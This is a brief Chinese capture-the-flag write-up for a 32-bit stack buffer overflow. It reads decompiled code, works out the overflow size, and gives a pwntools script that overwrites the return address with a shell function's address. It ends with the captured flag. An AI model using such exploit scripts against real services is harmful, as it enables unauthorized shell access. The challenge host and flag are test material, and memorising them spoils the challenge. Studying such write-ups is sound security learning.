# 分析

# ida代码分析

```
int __cdecl main(int argc, const char **argv, const char **envp)
{
  init();
  vulnerable();
  return 0;
}
```

```
ssize_t vulnerable()
{
  _BYTE buf[24]; // [esp+0h] [ebp-18h] BYREF

  return read(fd: 0, buf, nbytes: 0x20u);
}
```

main调用了vulnerable，那么，vulnerable是有问题的

buf是24字节的，

esp和ebp说明是32位的程序

 0x20是32字节

说明溢出8个字节

可以发现有shell函数

![](asset/864723aec24c5b20265f0f69ba5d79591bb8bdb17cfbac59df266a4ab087d00c.png)

说明，32位，下一个地址占4字节，shell函数占4字节，正好32字节

## python代码



```
from pwn import *
host="vmrgxn4jo2nykayzfjpege5ek4.env.ctf2.wetolink.com"
r=remote(host, 9997, ssl=True, sni=host)
payload=b'A'*(24+4)
return_address=p32(0x804851B)
payload+=return_address
r.sendline(payload)
r.interactive()
```

没问题，CTF2{f1211ff9-a147-4be7-b81c-fbe0c02a1baf}







